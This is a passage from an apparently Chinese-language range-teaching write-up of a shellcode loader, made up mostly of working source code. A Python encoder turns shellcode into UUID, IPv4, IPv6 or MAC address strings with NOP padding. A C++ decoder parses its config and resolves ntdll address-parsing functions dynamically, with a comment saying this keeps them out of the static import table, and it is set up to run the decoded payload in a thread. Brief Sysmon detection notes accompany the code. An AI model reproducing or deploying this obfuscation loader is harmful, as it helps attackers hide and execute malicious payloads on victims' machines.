    """解析配置并编码指定文件；返回 D02 退出码 0–4。"""
    # --help 在最前面短路，不触发配置读取与日志写出
    opts = parse_args(argv)
    if opts["help"]:
        usage()
        return EXIT_OK
    cfg_path, explicit = resolve_config_path(opts)
    cfg_file = load_json_object(cfg_path, explicit)
    cfg = merge_and_validate(opts, cfg_file)
    emit_log("INFO", "config.loaded", EXIT_OK,
             f"config loaded: mode={cfg['mode']} log_level={cfg['log_level']}",
             min_level=cfg["log_level"])
    # --selftest 只做内存中的确定性往返校验，不读 <SHELLCODE_FILE>
    if opts["selftest"]:
        run_selftest()
        return EXIT_OK
    try:
        with open(cfg["shellcode_file"], "rb") as fh:
            raw = fh.read(MAX_SHELLCODE_BYTES + 1)
    except OSError as exc:
        raise CodecError(EXIT_PERM, "E_PERM", f"shellcode read denied: {type(exc).__name__}")
    # 一次编码成行列表，头部含 orig/padded/count 供 C++ 侧核对
    lines, orig, padded = encode_bytes(raw, cfg["mode"])
    emit_log("DEBUG", "shellcode.read", EXIT_OK, "raw shellcode loaded",
             count=orig, min_level=cfg["log_level"])
    emit_log("DEBUG", "shellcode.padded", EXIT_OK, "NOP padding applied",
             count=padded - orig, min_level=cfg["log_level"])
    write_encoded_file(cfg["encoded_txt"], lines)
    # 日志只记条数与摘要前 8 位十六进制（在头部中），不记任何编码文本行
    emit_log("INFO", "encoded.written", EXIT_OK,
             f"encoded array written: mode={cfg['mode']} lines={len(lines) - 1}",
             count=padded, min_level=cfg["log_level"])
    print(f"encoded ok: mode={cfg['mode']} orig={orig} padded={padded} lines={len(lines) - 1}")
    return EXIT_OK


def main(argv: List[str]) -> int:
    """程序入口：捕获受控异常与未预期异常，统一写 fatal 并返回 D02 退出码。"""
    # 受控错误来自参数、JSON、路径与编码校验，保留其短码与退出码
    try:
        return run(argv)
    except CodecError as exc:
        emit_log("ERROR", "fatal", exc.code, "aborted",
                 err=f"{exc.short}: {exc.detail}")
        print(f"encode failed [{exc.short}]: {exc.detail}", file=sys.stderr)
        return exc.code
    except Exception as exc:  # noqa: BLE001 - 兜底未预期异常，归 E_INTERNAL(2)
        # 未预期异常只记类型名，避免异常文本携带本机路径或载荷片段
        emit_log("ERROR", "fatal", EXIT_INTERNAL, "aborted",
                 err=f"E_INTERNAL: {type(exc).__name__}")
        print(f"encode failed [E_INTERNAL]: {type(exc).__name__}", file=sys.stderr)
        return EXIT_INTERNAL


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
```
条件：见卡头前提；`run` 在读文件前完成四层配置合并，`main` 只负责统一日志与退出码；`--help` 与 `--selftest` 均不进入编码写入路径。
检测/噪声：成功写入 `<ENCODED_TXT>` 时可产生 Sysmon 11（FileCreate，若启用）与高熵文本数组；`fatal` 日志的 `rc` 为 0–4 分类值，不含原文编码串。

### 7. 解码侧：文件头、常量与受控错误

本段给出 `decode_addresses.cpp` 的导入、链接库指令、模式块长表、编译期默认宏，以及 `CardError` 与命令行/运行配置结构体。默认宏仅含隔离靶场相对路径，不含真实地址或凭据。

```cpp
// decode_addresses.cpp 第 1/11 段：文件头、常量、受控错误与配置结构体
#include <algorithm>
#include <cctype>
#include <cmath>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <fstream>
#include <sstream>
#include <stdexcept>
#include <string>
#include <typeinfo>
#include <utility>
#include <vector>
#include <windows.h>
#include <rpc.h>
#include <ws2tcpip.h>

// rpcrt4.lib 提供 UuidFromStringA；ws2_32.lib 提供 inet_pton 回退路径所需的辅助声明。
// ntdll 导出采用 GetProcAddress 动态解析，因此不链接 ntdll.lib，避免静态导入表暴露。
#pragma comment(lib, "rpcrt4.lib")
#pragma comment(lib, "ws2_32.lib")

#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"            // 配置入口默认路径（隔离靶场）
#endif
#ifndef CSKF_ENCODED_TXT_DEFAULT
#define CSKF_ENCODED_TXT_DEFAULT "./out/encoded.txt" // <ENCODED_TXT> 编译期默认宏
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"                // D02 第 4 节默认日志级别
#endif

namespace {

constexpr int EXIT_OK = 0, EXIT_ARG = 1, EXIT_INTERNAL = 2, EXIT_VERIFY = 3, EXIT_PERM = 4;
constexpr size_t MAX_CONFIG_BYTES = 1024 * 1024;       // D02 第 2.4 节：配置 ≤1 MiB
constexpr size_t MAX_SHELLCODE_BYTES = 16 * 1024 * 1024; // 解码缓冲 ≤16 MiB
constexpr size_t MAX_ENCODED_BYTES = 64 * 1024 * 1024;   // 行式数组文件上限，防止超大文本耗尽内存
constexpr size_t MAX_LINES = 4194304;                  // IPv4 模式下 16 MiB 约 4,194,304 行
constexpr size_t MAX_PATH_CHARS = 260;                 // D02 path 类型长度上限
constexpr DWORD WAIT_THREAD_MS = 30000;                // 等待自建执行线程的上限
const char* const COMPONENT = "addrcodec";             // 与 Python 编码侧保持同一组件短名

// CardError：受控业务错误，携带 D02 退出码、短码与不含载荷的单行原因。
struct CardError : std::runtime_error {
    int code;
    std::string shortCode;
    CardError(int c, const char* s, const std::string& d)
        : std::runtime_error(d), code(c), shortCode(s) {}
};

// Options：命令行解析结果；空串表示“未通过命令行设置”，由下一层补齐。
struct Options {
    std::string config, mode, encodedTxt, logLevel;
    bool help = false, selftest = false, keepPadding = false, noExec = false;
};

// RuntimeConfig：四层合并与校验后的最终运行参数。
struct RuntimeConfig {
    std::string mode, encodedTxt, logLevel;
};

// FileHeader：<ENCODED_TXT> 首行元信息，供解码侧核对模式、长度与尾部填充。
struct FileHeader {
    std::string mode, sha256Prefix;
    size_t orig = 0, padded = 0, count = 0;
};

int g_minLogLevel = 20;  // 当前生效的日志级别阈值，INFO=20

// blockSizeOf：把模式名映射到单条编码文本对应的还原字节数；非法模式返回 0。
// 输入模式字符串，输出定长块大小；未知模式由调用方按 E_ARG 拒绝。
size_t blockSizeOf(const std::string& mode) {
    if (mode == "uuid" || mode == "ipv6") return 16;
    if (mode == "mac") return 6;
    if (mode == "ipv4") return 4;
    return 0;
}
```
条件：见卡头前提；本段只定义类型与常量，没有系统调用与外部副作用。
检测/噪声：无独立行为，随主流程（解析、解码、执行）触发。

### 8. 解码侧：日志转义与 JSON Lines 输出

本段实现 `nowUtc`、`jsonEscape` 与 `emitLog`，按 D02 第 4 节输出 UTF-8 无 BOM 的 JSON Lines 到 `stderr`。固定字段每行必出，错误行才附 `err`，不写编码文本行或载荷字节。

```cpp
// decode_addresses.cpp 第 2/11 段：UTC 时间戳、JSON 字符串转义与 JSON Lines 输出
// nowUtc：返回 RFC 3339 UTC 毫秒时间戳（带 Z）；用 GetSystemTime 直接取 UTC，避免本地时区偏移。
std::string nowUtc() {
    SYSTEMTIME st{};
    GetSystemTime(&st);  // 恒为 UTC，不依赖系统时区设置
    char buf[32];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute,
                  st.wSecond, st.wMilliseconds);
    return buf;
}

// jsonEscape：把任意 UTF-8 文本转义为合法 JSON 字符串内容；控制字符用 \u00XX 表示。
// 输入原始字符串，输出可直接放入双引号之间的转义结果，避免日志被注入换行或伪字段。
std::string jsonEscape(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 8);
    for (unsigned char c : s) {
        // 常见短转义优先处理，保证 JSONL 单行可读
        if (c == '"') { out += "\\\""; continue; }
        if (c == '\\') { out += "\\\\"; continue; }
        if (c == '\n') { out += "\\n"; continue; }
        if (c == '\r') { out += "\\r"; continue; }
        if (c == '\t') { out += "\\t"; continue; }
        // 其余控制字符统一用 \u00XX 转义，防止破坏 JSONL 行结构
        if (c < 0x20) {
            char hex[8];
            std::snprintf(hex, sizeof(hex), "\\u%04x", static_cast<unsigned>(c));
            out += hex;
        } else {
            out += static_cast<char>(c);  // UTF-8 多字节序列原样保留
        }
    }
    return out;
}

// emitLog：按 D02 第 4 节写一条 JSON Lines 日志到 stderr；低于阈值直接丢弃。
// 输入级别、事件名、结果码、单行消息、可选错误短码与可选字节数；不抛异常。
void emitLog(int level, const char* event, int rc, const std::string& msg,
             const char* err = nullptr, long long bytes = -1) {
    if (level < g_minLogLevel) return;  // 级别过滤在序列化之前完成
    const char* levelName = (level == 10) ? "DEBUG" :
                            (level == 30) ? "WARN" :
                            (level == 40) ? "ERROR" : "INFO";
    std::string line = "{\"ts\":\"" + nowUtc() + "\",\"level\":\"" + levelName +
                       "\",\"component\":\"" + COMPONENT + "\",\"event\":\"" + event +
                       "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":" + std::to_string(rc) +
                       ",\"msg\":\"" + jsonEscape(msg.substr(0, 256)) + "\"";
    // 仅在失败路径追加 err 字段，避免成功行出现 null 占位
    if (err && *err) line += ",\"err\":\"" + jsonEscape(std::string(err).substr(0, 256)) + "\"";
    // bytes 记本次读写的载荷长度，不是缓冲区容量；-1 表示不适用
    if (bytes >= 0) line += ",\"bytes\":" + std::to_string(bytes);
    line += "}\n";
    std::fwrite(line.data(), 1, line.size(), stderr);  // 日志故障不伪装成主流程失败
    std::fflush(stderr);
}
```
条件：见卡头前提；本段只写 `stderr`，不写 `<ENCODED_TXT>` 或日志文件。
检测/噪声：无独立行为，随主流程触发；`msg` 与 `err` 均截断至 256 字符并做 JSON 转义。

### 9. 解码侧：UTF-8 校验与严格 JSON 词法

本段用最小自写解析器读取 `cskf.json`，拒绝 BOM、非 UTF-8、非法转义与超长输入。JSON 字符串解析支持 `\uXXXX` 及代理对并编码为 UTF-8，避免额外第三方依赖。

```cpp
// decode_addresses.cpp 第 3/11 段：UTF-8 校验与 JSON 词法（字符串/转义）
// utf8Validate：按 RFC 3629 校验字节序列，拒绝孤立续字节、过长编码与越界码点。
// 输入字节串，输出是否合法 UTF-8；JSON 解析前先调用，保证文本层无 BOM 与乱码。
bool utf8Validate(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }  // ASCII 单字节
        // 依据首字节确定序列长度与首个码点，限定最小码点防止过长编码
        size_t n = (c >= 0xC2 && c <= 0xDF) ? 2 :
                   (c >= 0xE0 && c <= 0xEF) ? 3 :
                   (c >= 0xF0 && c <= 0xF4) ? 4 : 0;
        if (n == 0 || i + n > s.size()) return false;
        uint32_t cp = c & (n == 2 ? 0x1F : n == 3 ? 0x0F : 0x07);
        for (size_t k = 1; k < n; ++k) {
            unsigned char d = static_cast<unsigned char>(s[i + k]);
            if ((d & 0xC0) != 0x80) return false;  // 续字节必须形如 10xxxxxx
            cp = (cp << 6) | (d & 0x3F);
        }
        // 校验码点下界、非代理区与上界，排除 U+0000..U+0010FFFF 之外的非法值
        if (n == 2 && cp < 0x80) return false;
        if (n == 3 && (cp < 0x800 || (cp >= 0xD800 && cp <= 0xDFFF))) return false;
        if (n == 4 && (cp < 0x10000 || cp > 0x10FFFF)) return false;
        i += n;
    }
    return true;
}

// JsonValue：最小 JSON 值模型；对象用有序对数组以检测重复键。
struct JsonValue {
    enum Type { Null, Bool, Number, String, Array, Object } type = Null;
    bool boolean = false;
    double number = 0;
    std::string text;
    std::vector<JsonValue> array;
    std::vector<std::pair<std::string, JsonValue>> object;
};

// JsonParser：单遍递归下降解析器，所有方法失败返回 false 并由顶层映射为 E_JSON。
struct JsonParser {
    const std::string& s;
    size_t pos = 0;
    std::string err;
    explicit JsonParser(const std::string& input) : s(input) {}

    void skipWs();                              // 跳过 RFC 8259 允许的四种空白
    bool parseHex4(uint32_t& out);              // 读取 4 位十六进制
    static void appendUtf8(uint32_t cp, std::string& out); // 码点转 UTF-8
    bool parseString(std::string& out);         // 解析双引号字符串与转义
    bool parseNumber(JsonValue& out);           // 解析严格 JSON 数字
    bool parseLiteral(const char* lit, JsonValue::Type t, JsonValue& out);
    bool parseValue(JsonValue& out, int depth); // 按 depth 限深解析任意值
    bool parseObject(JsonValue& out, int depth);// 解析对象并拒绝重复键
    bool parseArray(JsonValue& out, int depth); // 解析数组
};

void JsonParser::skipWs() {
    // 只接受空格、制表、LF、CR，其他控制字符由后续解析自然拒绝
    while (pos < s.size() && (s[pos] == ' ' || s[pos] == '\t' ||
                              s[pos] == '\n' || s[pos] == '\r')) ++pos;
}

bool JsonParser::parseHex4(uint32_t& out) {
    // 必须恰好有 4 位十六进制数字，否则报语法错误
    if (pos + 4 > s.size()) return false;
    out = 0;
    for (int k = 0; k < 4; ++k) {
        unsigned char c = static_cast<unsigned char>(s[pos++]);
        uint32_t v = (c >= '0' && c <= '9') ? static_cast<uint32_t>(c - '0') :
                     (c >= 'a' && c <= 'f') ? static_cast<uint32_t>(c - 'a' + 10) :
                     (c >= 'A' && c <= 'F') ? static_cast<uint32_t>(c - 'A' + 10) : 16;
        if (v > 15) return false;
        out = (out << 4) | v;
    }
    return true;
}

void JsonParser::appendUtf8(uint32_t cp, std::string& out) {
    // 按码点范围输出 1–4 字节 UTF-8，代理对在 parseString 中先合并为码点
    if (cp < 0x80) out += static_cast<char>(cp);
    else if (cp < 0x800) {
        out += static_cast<char>(0xC0 | (cp >> 6));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    } else if (cp < 0x10000) {
        out += static_cast<char>(0xE0 | (cp >> 12));
        out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    } else {
        out += static_cast<char>(0xF0 | (cp >> 18));
        out += static_cast<char>(0x80 | ((cp >> 12) & 0x3F));
        out += static_cast<char>(0x80 | ((cp >> 6) & 0x3F));
        out += static_cast<char>(0x80 | (cp & 0x3F));
    }
}

// parseString：解析带转义的 JSON 字符串；输入为解析器当前位置，输出 UTF-8 文本。
// 失败时置 err 并返回 false；非法控制字符与孤立代理对均拒绝。
bool JsonParser::parseString(std::string& out) {
    if (pos >= s.size() || s[pos] != '"') { err = "expected string"; return false; }
    ++pos;  // 消耗起始双引号
    out.clear();
    while (pos < s.size()) {
        unsigned char c = static_cast<unsigned char>(s[pos++]);
        if (c == '"') return true;         // 遇到闭合双引号，字符串解析成功
        if (c < 0x20) { err = "unescaped control char"; return false; }
        if (c != '\\') { out += static_cast<char>(c); continue; }
        // 转义分支：处理 RFC 8259 的 8 种转义与 \uXXXX 代理对
        if (pos >= s.size()) { err = "truncated escape"; return false; }
        char e = s[pos++];
        if (e == '"' || e == '\\' || e == '/') out += e;
        else if (e == 'b') out += '\b';
        else if (e == 'f') out += '\f';
        else if (e == 'n') out += '\n';
        else if (e == 'r') out += '\r';
        else if (e == 't') out += '\t';
        else if (e == 'u') {
            uint32_t cp = 0;
            if (!parseHex4(cp)) { err = "bad unicode escape"; return false; }
            // 高代理需紧跟低代理，否则拒绝孤立代理对
            if (cp >= 0xD800 && cp <= 0xDBFF) {
                if (pos + 2 > s.size() || s[pos] != '\\' || s[pos + 1] != 'u') {
                    err = "unpaired high surrogate"; return false;
                }
                pos += 2;
                uint32_t lo = 0;
                if (!parseHex4(lo) || lo < 0xDC00 || lo > 0xDFFF) {
                    err = "bad low surrogate"; return false;
                }
                cp = 0x10000 + ((cp - 0xD800) << 10) + (lo - 0xDC00);
            } else if (cp >= 0xDC00 && cp <= 0xDFFF) {
                err = "unpaired low surrogate"; return false;
            }
            appendUtf8(cp, out);
        } else { err = "unknown escape"; return false; }
    }
    err = "unterminated string";
    return false;
}
```
条件：见卡头前提；本段仅做内存中的文本解析，不访问文件与 Win32 API。
检测/噪声：无独立行为，随配置加载（`<CONFIG_FILE>`）触发；解析失败只记 `fatal` 的 `E_JSON` 短码。

### 10. 解码侧：JSON 值递归解析与顶层校验

本段完成数字、字面量、对象与数组解析，并强制 UTF-8、无 BOM、无重复键、无尾随内容与递归深度 ≤32；任何违规统一映射为 `E_JSON`（退出 3）。

```cpp
// decode_addresses.cpp 第 4/11 段：JSON 值递归解析与顶层校验
// parseNumber：按 RFC 8259 数字语法消费一个数字，并拒绝非有限浮点值。
bool JsonParser::parseNumber(JsonValue& out) {
    size_t start = pos;
    if (pos < s.size() && s[pos] == '-') ++pos;  // 可选负号
    // 整数部分：只能是单个 0，或 1–9 开头的十进制串（禁止前导零与正号）
    if (pos >= s.size()) { err = "bad number"; return false; }
    if (s[pos] == '0') ++pos;
    else if (s[pos] >= '1' && s[pos] <= '9') {
        while (pos < s.size() && s[pos] >= '0' && s[pos] <= '9') ++pos;
    } else { err = "bad number"; return false; }
    // 可选小数部分：小数点后必须至少一位数字
    if (pos < s.size() && s[pos] == '.') {
        ++pos;
        if (pos >= s.size() || !std::isdigit(static_cast<unsigned char>(s[pos]))) {
            err = "bad fraction"; return false;
        }
        while (pos < s.size() && std::isdigit(static_cast<unsigned char>(s[pos]))) ++pos;
    }
    // 可选指数部分：e/E 后允许可选符号与至少一位数字
    if (pos < s.size() && (s[pos] == 'e' || s[pos] == 'E')) {
        ++pos;
        if (pos < s.size() && (s[pos] == '+' || s[pos] == '-')) ++pos;
        if (pos >= s.size() || !std::isdigit(static_cast<unsigned char>(s[pos]))) {
            err = "bad exponent"; return false;
        }
        while (pos < s.size() && std::isdigit(static_cast<unsigned char>(s[pos]))) ++pos;
    }
    // 用 strtod 转换子串；NaN/Infinity 由 isfinite 排除
    std::string token = s.substr(start, pos - start);
    char* end = nullptr;
    out.number = std::strtod(token.c_str(), &end);
    if (end != token.c_str() + token.size() || !std::isfinite(out.number)) {
        err = "non-finite number"; return false;
    }
    out.type = JsonValue::Number;
    return true;
}

bool JsonParser::parseLiteral(const char* lit, JsonValue::Type t, JsonValue& out) {
    // 精确匹配 true/false/null 字面量，避免把 trueX 当成 true
    size_t n = std::strlen(lit);
    if (s.compare(pos, n, lit) != 0) { err = "bad literal"; return false; }
    pos += n;
    out.type = t;
    out.boolean = (t == JsonValue::Bool && lit[0] == 't');
    return true;
}

bool JsonParser::parseObject(JsonValue& out, int depth) {
    // 深度上限防止恶意嵌套配置耗尽栈空间
    if (depth > 32) { err = "depth limit"; return false; }
    ++pos;  // 消耗 '{'
    out.type = JsonValue::Object;
    skipWs();
    if (pos < s.size() && s[pos] == '}') { ++pos; return true; }
    while (true) {
        skipWs();
        // 对象键必须是字符串，且不得与已有键重复（D02 第 5.2 节 E_JSON）
        std::string key;
        if (!parseString(key)) return false;
        for (const auto& kv : out.object) {
            if (kv.first == key) { err = "duplicate key"; return false; }
        }
        skipWs();
        if (pos >= s.size() || s[pos] != ':') { err = "expected colon"; return false; }
        ++pos;
        skipWs();
        JsonValue val;
        if (!parseValue(val, depth + 1)) return false;
        out.object.emplace_back(key, std::move(val));
        skipWs();
        if (pos >= s.size()) { err = "unterminated object"; return false; }
        if (s[pos] == '}') { ++pos; return true; }
        if (s[pos] != ',') { err = "expected comma"; return false; }
        ++pos;
    }
}

bool JsonParser::parseArray(JsonValue& out, int depth) {
    if (depth > 32) { err = "depth limit"; return false; }
    ++pos;  // 消耗 '['
    out.type = JsonValue::Array;
    skipWs();
    if (pos < s.size() && s[pos] == ']') { ++pos; return true; }
    while (true) {
        skipWs();
        JsonValue val;
        if (!parseValue(val, depth + 1)) return false;
        out.array.push_back(std::move(val));
        skipWs();
        if (pos >= s.size()) { err = "unterminated array"; return false; }
        if (s[pos] == ']') { ++pos; return true; }
        if (s[pos] != ',') { err = "expected comma"; return false; }
        ++pos;
    }
}

bool JsonParser::parseValue(JsonValue& out, int depth) {
    // 递归入口：按首字符分派到对象、数组、字符串、数字或字面量
    if (depth > 32) { err = "depth limit"; return false; }
    skipWs();
    if (pos >= s.size()) { err = "unexpected end"; return false; }
    char c = s[pos];
    if (c == '{') return parseObject(out, depth);
    if (c == '[') return parseArray(out, depth);
    if (c == '"') {
        out.type = JsonValue::String;
        return parseString(out.text);
    }
    if (c == '-' || (c >= '0' && c <= '9')) return parseNumber(out);
    if (c == 't') return parseLiteral("true", JsonValue::Bool, out);
    if (c == 'f') return parseLiteral("false", JsonValue::Bool, out);
    if (c == 'n') return parseLiteral("null", JsonValue::Null, out);
    err = "unexpected character";
    return false;
}

// parseStrictJson：顶层入口；校验 UTF-8 无 BOM、单值且无尾随内容，失败填 err。
// 输入原始配置字节串，输出 JsonValue 与错误原因；供 loadRuntimeConfig 映射 E_JSON。
bool parseStrictJson(const std::string& raw, JsonValue& out, std::string& err) {
    if (raw.size() > MAX_CONFIG_BYTES) { err = "config exceeds 1 MiB"; return false; }
    if (raw.size() >= 3 && static_cast<unsigned char>(raw[0]) == 0xEF &&
        static_cast<unsigned char>(raw[1]) == 0xBB &&
        static_cast<unsigned char>(raw[2]) == 0xBF) { err = "UTF-8 BOM rejected"; return false; }
    if (!utf8Validate(raw)) { err = "non-UTF-8 config"; return false; }
    JsonParser parser(raw);
    if (!parser.parseValue(out, 0)) { err = parser.err; return false; }
    parser.skipWs();
    if (parser.pos != raw.size()) { err = "trailing content"; return false; }
    return true;
}
```
条件：见卡头前提；本段只解析内存文本，不访问文件系统；递归深度限制为 32。
检测/噪声：无独立行为，随配置加载触发；`fatal` 的 `err` 仅写短码与语法类别，不写配置原文。

### 11. 解码侧：命令行解析与四层配置合并

本段按 D02 第 3.2 节合并命令行、`CSKF_*` 环境变量、JSON 字段与编译期默认宏，并校验模式、日志级别与路径约束。新增 `--keep-padding`（保留尾部 `\x90` 用于对比）与 `--no-exec`（只解码校验不执行）两个靶场教学开关。

```cpp
// decode_addresses.cpp 第 5/11 段：命令行解析与四层配置合并
// levelValue：把日志级别枚举映射到数值阈值；非法级别返回 -1，由调用方按 E_ARG 拒绝。
int levelValue(const std::string& s) {
    if (s == "DEBUG") return 10;
    if (s == "INFO") return 20;
    if (s == "WARN") return 30;
    if (s == "ERROR") return 40;
    return -1;
}

// parseArgs：解析白名单命令行选项；未知选项或缺值抛 CardError(1, "E_ARG")。
Options parseArgs(int argc, char** argv) {
    Options o;  // 空串表示未设置，合并时由下一层补齐
    for (int i = 1; i < argc; ++i) {
        std::string t = argv[i];
        // 四个无值开关：只改变教学路径，不改变配置层级
        if (t == "--help") { o.help = true; continue; }
        if (t == "--selftest") { o.selftest = true; continue; }
        if (t == "--keep-padding") { o.keepPadding = true; continue; }
        if (t == "--no-exec") { o.noExec = true; continue; }
        // 有值选项统一为 --key value，缺值或下一个 token 是选项时报错
        std::string* slot = nullptr;
        if (t == "--config") slot = &o.config;
        else if (t == "--mode") slot = &o.mode;
        else if (t == "--encoded-txt") slot = &o.encodedTxt;
        else if (t == "--log-level") slot = &o.logLevel;
        else throw CardError(EXIT_ARG, "E_ARG", "unknown argument: " + t);
        if (i + 1 >= argc || std::string(argv[i + 1]).rfind("--", 0) == 0)
            throw CardError(EXIT_ARG, "E_ARG", "missing value for " + t);
        *slot = argv[++i];
    }
    return o;
}

// envOr：读取 CSKF_<NAME> 环境变量；未设置或空串时回退下一层默认值。
std::string envOr(const char* key, const std::string& fallback) {
    const char* v = std::getenv(key);
    return (v && *v) ? std::string(v) : fallback;
}

// validatePath：校验 path 类型长度 ≤260 且相对路径不含 .. 越界段。
std::string validatePath(const std::string& v, const char* field) {
    if (v.empty() || v.size() > MAX_PATH_CHARS || v.find('\0') != std::string::npos)
        throw CardError(EXIT_ARG, "E_ARG", std::string(field) + ": invalid path");
    // Windows 绝对路径形如 C:\... 或 UNC \\...；其余按相对路径检查目录段
    bool absolute = (v.size() >= 2 && v[1] == ':') || v.rfind("\\\\", 0) == 0;
    if (!absolute) {
        std::string norm = v;
        std::replace(norm.begin(), norm.end(), '\\', '/');
        std::istringstream iss(norm);
        std::string seg;
        while (std::getline(iss, seg, '/')) {
            if (seg == "..") throw CardError(EXIT_ARG, "E_ARG",
                                            std::string(field) + ": path escapes cwd");
        }
    }
    return v;
}

// findJsonField：在顶层对象中按字段名查找；未找到返回 nullptr。
const JsonValue* findJsonField(const JsonValue& obj, const char* name) {
    if (obj.type != JsonValue::Object) return nullptr;
    for (const auto& kv : obj.object) {
        if (kv.first == name) return &kv.second;
    }
    return nullptr;
}

// loadRuntimeConfig：合并四层配置并做最终校验；返回可直接使用的运行参数。
// 显式 --config/CSKF_CONFIG 不存在抛 E_ARG(1)；JSON 语法/类型问题抛 E_JSON/E_VERIFY(3)。
RuntimeConfig loadRuntimeConfig(const Options& o) {
    // 配置入口优先级：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT
    std::string envConfig = envOr("CSKF_CONFIG", "");
    bool explicitCfg = !o.config.empty() || !envConfig.empty();
    std::string cfgPath = validatePath(
        !o.config.empty() ? o.config : envOr("CSKF_CONFIG", CSKF_CONFIG_DEFAULT), "config");
    std::string raw;
    std::ifstream fin(cfgPath, std::ios::binary);
    if (fin) {
        std::ostringstream ss;
        ss << fin.rdbuf();
        raw = ss.str();
    } else if (explicitCfg) {
        throw CardError(EXIT_ARG, "E_ARG", "explicit config file not found");
    }
    JsonValue root;
    if (!raw.empty()) {
        std::string jerr;
        // 默认路径不存在时 raw 为空，直接跳过文件层；存在则必须严格合法
        if (!parseStrictJson(raw, root, jerr))
            throw CardError(EXIT_VERIFY, "E_JSON", jerr);
        if (root.type != JsonValue::Object)
            throw CardError(EXIT_VERIFY, "E_JSON", "top-level JSON must be an object");
        // 未知字段只记数量并忽略，不输出字段名与字段值
        int unknown = 0;
        for (const auto& kv : root.object) {
            if (kv.first != "encoded_txt" && kv.first != "log_level" &&
                kv.first != "shellcode_file") ++unknown;
        }
        if (unknown) emitLog(30, "config.unknown_field", EXIT_OK,
                             "unknown config field(s) ignored: count=" + std::to_string(unknown));
    }
    // getStr：读取顶层字符串字段并做类型校验；未找到返回空串，类型不符抛 E_VERIFY(3)。
    auto getStr = [&](const char* key) -> std::string {
        const JsonValue* v = findJsonField(root, key);
        if (!v) return "";
        if (v->type != JsonValue::String)
            throw CardError(EXIT_VERIFY, "E_VERIFY", std::string(key) + ": expected string");
        return v->text;
    };
    std::string jsonEncoded = getStr("encoded_txt");
    std::string jsonLevel = getStr("log_level");
    RuntimeConfig cfg;
    // 逐字段四层合并：命令行 > 环境变量 > JSON > 编译期默认宏
    cfg.encodedTxt = validatePath(
        !o.encodedTxt.empty() ? o.encodedTxt :
        envOr("CSKF_ENCODED_TXT", jsonEncoded.empty() ? CSKF_ENCODED_TXT_DEFAULT : jsonEncoded),
        "encoded_txt");
    cfg.logLevel = !o.logLevel.empty() ? o.logLevel :
                   envOr("CSKF_LOG_LEVEL", jsonLevel.empty() ? CSKF_LOG_LEVEL_DEFAULT : jsonLevel);
    // 模式为解码侧局部选项，按头部自动或显式指定校验
    cfg.mode = !o.mode.empty() ? o.mode : envOr("CSKF_DECODE_MODE", "auto");
    if (cfg.mode != "auto" && blockSizeOf(cfg.mode) == 0)
        throw CardError(EXIT_ARG, "E_ARG", "mode must be auto|uuid|ipv4|ipv6|mac");
    int lv = levelValue(cfg.logLevel);
    if (lv < 0) throw CardError(EXIT_ARG, "E_ARG", "log_level enum invalid");
    g_minLogLevel = lv;
    emitLog(20, "config.loaded", EXIT_OK,
            "config loaded: mode=" + cfg.mode + " log_level=" + cfg.logLevel);
    return cfg;
}

void usage() {
    // 用法文本只列本卡选项，不写真实文件路径与地址
    std::printf("usage: decode_addresses.exe [--config <path>] [--mode auto|uuid|ipv4|ipv6|mac]"
                " [--encoded-txt <path>] [--log-level LEVEL] [--keep-padding] [--no-exec]"
                " [--selftest] [--help]\n");
}
```
条件：见卡头前提；`--config` 显式指定但不存在退出 1，`--keep-padding` 与 `--no-exec` 仅影响执行阶段。
检测/噪声：无独立行为，随配置加载触发；日志不输出配置原文与绝对路径。

### 12. 解码侧：ntdll 动态解析、UUID 与 IPv4 还原

本段动态取得 `ntdll!RtlIpv4StringToAddressA` / `RtlIpv6StringToAddressA` 指针（导出不可用时由后续自写解析器回退），并定义 `UuidFromStringA` 与 IPv4 两种行解码原语。UUID 写入调用方提供的 16 字节缓冲，无需 `RpcStringFreeA`。

```cpp
// decode_addresses.cpp 第 6/11 段：ntdll 动态解析、UUID 与 IPv4 行解码
// AddressApis：保存从 ntdll 动态解析的两个地址文本解析函数指针。
struct AddressApis {
    using Ip4Fn = LONG (WINAPI *)(PCSTR, BOOLEAN, PCSTR*, in_addr*);
    using Ip6Fn = LONG (WINAPI *)(PCSTR, PCSTR*, in6_addr*);  // IPv6 版本无 Strict 参数
    Ip4Fn ipv4 = nullptr;
    Ip6Fn ipv6 = nullptr;
};
AddressApis g_apis{};  // 全局函数指针表，供统一签名的行解码器调用

// resolveNtdllApis：从当前进程已加载的 ntdll.dll 取 RtlIpv4/Ipv6StringToAddressA。
// 输入无；输出填充 g_apis；任一导出缺失时保持 nullptr，由自写解析器回退。
void resolveNtdllApis() {
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    if (!ntdll) {
        emitLog(30, "api.resolve", EXIT_OK, "ntdll.dll not found; using built-in parsers");
        return;
    }
    // 仅在需要时解析导出；GetProcAddress 本身不产生网络行为
    g_apis.ipv4 = reinterpret_cast<AddressApis::Ip4Fn>(
        GetProcAddress(ntdll, "RtlIpv4StringToAddressA"));
    g_apis.ipv6 = reinterpret_cast<AddressApis::Ip6Fn>(
        GetProcAddress(ntdll, "RtlIpv6StringToAddressA"));
    emitLog(10, "api.resolve", EXIT_OK, std::string("ntdll rtl ipv4=") +
            (g_apis.ipv4 ? "1" : "0") + " ipv6=" + (g_apis.ipv6 ? "1" : "0"));
}

// hexVal：把单个字符转为 0–15 的数值；非十六进制返回 -1。
int hexVal(char c) {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
}

